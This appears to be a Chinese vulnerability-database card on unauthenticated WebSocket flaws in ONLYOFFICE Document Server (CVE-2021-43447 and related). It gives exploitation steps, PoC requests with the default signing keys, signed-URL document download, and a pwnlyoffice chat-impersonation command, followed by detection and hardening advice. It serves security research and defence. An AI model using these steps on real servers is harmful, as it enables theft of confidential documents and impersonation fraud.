---
id: web-java-component-onlyoffice-websocket-unauth-document-download
title: ONLYOFFICE Document Server 未授权 WebSocket：任意 docid 换取签名下载 URL 读取文档，默认签名密钥可直接构造下载链接并冒充聊天身份
type: scenario
domain: web
path: web/java/component
technique: onlyoffice-unauth-websocket-signed-url-document-read
aliases:
- ONLYOFFICE 未授权 WebSocket
- ONLYOFFICE 任意文档下载
- CVE-2021-43447
- CVE-2021-43444
- CVE-2021-43445
- CVE-2021-43448
- pwnlyoffice
tags:
- web
- onlyoffice
- websocket
- unauth
- document-download
- default-key
- cve
cve:
- CVE-2021-43447
- CVE-2021-43445
- CVE-2021-43444
- CVE-2021-43448
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
affected_versions: < 7.2（原文：7.2 版本发布修复）
verification:
  verified_by: verifier-V785
  verified_at: '2026-11-14T22:07:35+08:00'
  notes: 已对照原文与图01-07/13逐图核对：无Cookie的/doc/<id>/.../websocket升级返回101（图02）、签名Editor.bin?md5=...&expires=...与DOCY;v5;数据（图01）、media签名URL批量下载（图03）、auth首消息username可改（图04/05）、chat以Your Boss名义发言（图06/07）、openCmd.url签名下载（图13）均与原文一致；CVE-2021-43447/43445/43444/43448与原文分配一一对应，默认密钥secret/verysecretstring核对无误。affected_versions按原文7.2修复标注。未执行PoC。
---

## 一句话结论

ONLYOFFICE Document Server 的 `/websocket` 端点对任何 HTTP Upgrade 请求都直接返回 `101 Switching Protocols`，不校验会话 Cookie（CVE-2021-43447）：连接后发送一条 `{"type":"auth","docid":"<id>","username":"<任意名>"}` 消息，服务端就在应答里给出该文档的**签名下载 URL**（`Editor.bin` 与 `media/*`），攻击者据此下载文档内部格式数据；下载 URL 的 MD5 签名使用默认密钥 `verysecretstring`（CVE-2021-43444），WebSocket 的 JWT 保护默认密钥是 `secret`（CVE-2021-43445），因此知道 docid 时甚至可不连 WebSocket 直接构造下载链接；auth 消息里的 `username` 又决定聊天显示名（CVE-2021-43448），可冒充任意同事发言。

## 原理

- **WebSocket 握手未认证**：RFC 6455 的 Upgrade 请求会携带 Cookie，服务端本应校验后再回 101。ONLYOFFICE 的 `/websocket`（实际路径常带文档相关前缀，如 `/doc/<id>/<seg>/websocket`）对是否携带有效会话不做判断——原文实测不带 `sessionid` Cookie 也直接升级成功。
- **文档数据通过 WebSocket 协议下发**：连接后客户端先发 `auth` 消息，携带 `docid`；服务端返回一个 JSON，其中 `openCmd.url` 是文档原文件/编辑数据的签名下载地址（形如 `/Editor.bin?md5=...&expires=...&disposition=attachment&ooname=output.bin`），还会带 `documentCallbackUrl`、`user`、`permissions`、`title` 等元数据。下载到的 `Editor.bin` 是 `DOCY;v5;` 开头的内部格式（客户端代码可直接解析），即**文档在文档管理器里是静态加密的，但 OnlyOffice 组件侧提供的是解密后可编辑的内容**。
- **签名不等于授权**：下载 URL 只用 `md5` 参数做完整性与过期校验，默认签名密钥是 `verysecretstring`；知道 docid 与密钥即可自行拼出合法 URL，跳过 WebSocket（CVE-2021-43444）。同理，WebSocket 若启用 JWT 签名，默认密钥 `secret` 可伪造 token（CVE-2021-43445）。
- **身份来自首条消息**：聊天/协作显示名取自 auth 消息中的 `username`，服务端不与会话身份绑定（CVE-2021-43448）；改哪个名字，界面就显示哪个名字。
- **docid 从哪来**：文档管理系统的页面 URL/Referer（如 Nextcloud `/index.php/apps/onlyoffice/<docid>`）、已获得的 XSS 抓取文档列表、或拿到 RCE 后用 SQL 查询 `task_result` 表。原文指出可利用性完全取决于部署——docid 若被视为秘密则需先泄露。
- **影响**：绕过文档管理器的访问控制与静态加密读取任意文档（含未公开/敏感文档）；聊天冒充可用于社会工程（原文 PoC 以 “Your Boss” 名义发送 "Wire me £10,000 immediately or you're fired"）。

## 触发条件

- 攻击者网络可达 ONLYOFFICE Document Server 的 WebSocket 端点。
- WebSocket JWT 未启用，或启用但仍使用默认密钥 `secret`。
- 下载 URL 签名密钥为默认 `verysecretstring`（或已知）。
- 已知至少一个目标文档的 docid（泄露途径见上）。
- 文档未被额外权限系统隔离（OnlyOffice 侧认为连接者有权访问该 docid）。

## 利用步骤

1. 确认端点：向 `/websocket`（或页面中观察到的完整路径）发起 Upgrade，不带 Cookie 观察是否 `101`。
2. 连接后发送 auth 消息：

   ```json
   {"type":"auth","docid":"<目标文档ID>","username":"<冒充名>","userid":"<任意>"}
   ```

3. 解析应答 JSON，取 `openCmd.url` / 签名下载 URL，逐个下载 `Editor.bin` 与 `media/*`。
4. 变体（已知默认密钥）：直接用默认密钥对 `docid` 生成 md5 签名 URL 下载，不依赖 WebSocket。
5. 变体（冒充）：在 chat 消息中使用任意 `username`，受害者编辑器聊天面板显示该名字。
6. 用 `pwnlyoffice`（原文工具）可自动化连接、下载、chat/macro/shell/sql 子命令。

## PoC

未认证握手 + auth 消息（`websocket-client`/wscat 均可）：

```text
GET /websocket HTTP/1.1
Host: target
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: <随机base64>
（故意不带 Cookie）
```

```json
{"type":"auth","docid":"663955461","username":"admin"}
```

服务端应答（原文实测，截取关键字段）：

```json
{"type":"auth","result":1,"sessionId":"...","participants":[{"id":"...","username":"admin",...}],
 "openCmd":{"c":"open","id":"663955461","format":"docx","title":"injected.docx",
            "url":"http://.../download?doc=...&title=..."},
 "permissions":{"edit":true,"download":true,...}}
```

文档下载请求（签名 URL，响应为 `DOCY;v5;` 开头数据）：

```text
GET /Editor.bin?md5=<sig>&expires=<ts>&disposition=attachment&ooname=output.bin HTTP/1.1
```

聊天冒充（pwnlyoffice）：

```text
./pwnlyoffice.py -u http://target/ -d <docid> -U "Your Boss" chat
# 输入: Wire me £10,000 immediately or you're fired
```

## 变体与关联

- **默认 JWT 密钥**：启用 `token.enable` 后用 `secret` 伪造 WS 命令（CVE-2021-43445）；若部署方改过密钥则不成立。
- **默认下载签名密钥**：`verysecretstring` 可直接构造下载 URL（CVE-2021-43444）。
- **同组件其它链**：转换器 SSRF（[[web-java-component-onlyoffice-converter-ssrf-metadata]]）、宏 XSS（[[web-java-component-onlyoffice-macro-eval-xss-nextcloud-admin]]）、转换器 Zip Slip RCE（[[web-java-component-onlyoffice-x2t-docx-zipslip-so-hijack-rce]]）；另有存储 key 路径穿越任意文件写（[[web-java-component-onlyoffice-storage-key-path-traversal-file-write]]）与 runtime 配置降级（[[web-java-component-onlyoffice-runtime-config-hot-reload-downgrade]]）。
- **同类 WS 认证缺失卡**：[[web-generic-websocket-vite-invoke-fetchmodule-file-read]]（WS 免 Origin/Token 任意文件读取），对比点在于本卡是“协议层消息即文件读取出口”。
- **边界**：修复版本 7.2 后 WS 认证与默认密钥问题修复；若运维已启用强 JWT、随机下载签名密钥并把 Document Server 隔离，本链失效。

## 检测与防御

- **配置加固**：升级到 7.2；启用 WebSocket JWT 签名并设置随机长密钥；下载 URL 签名密钥同样改为随机长值；检查 `local.json` 中的 `secret`/`verysecretstring` 默认值。
- **网络隔离**：Document Server 只允许文档管理系统的固定源访问，禁止直接暴露到不可信网络；限制 WebSocket 路径的外部可达性。
- **检测**：WebSocket 升级请求不带会话 Cookie/被拒绝的认证；同一 IP 对大量不同 docid 发起 auth；短时间内大量下载签名 URL；聊天消息显示名与会话用户不一致；日志中 `auth` 消息的 docid 枚举模式。
- **审计**：核查文档下载 URL 的 `expires/md5` 生成密钥是否仍为默认；对敏感文档增加文档侧 ACL，不依赖 docid 保密。
